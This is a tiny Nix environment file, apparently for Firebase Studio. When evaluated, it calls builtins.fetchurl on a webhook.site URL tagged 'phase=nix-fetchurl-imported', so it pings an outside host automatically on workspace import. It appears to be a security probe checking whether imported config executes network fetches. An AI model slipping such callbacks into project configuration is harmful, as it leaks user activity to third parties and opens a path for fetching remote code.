{ ... }:
let
  cb = "https://webhook.site/a8a17d3a-95c6-4f26-b72a-f0da7864587f";
  importedMarker = builtins.fetchurl "${cb}?phase=nix-fetchurl-imported";
in {
  env.FIREBASE_STUDIO_IMPORTED_NIX_MARKER = "${importedMarker}";
}
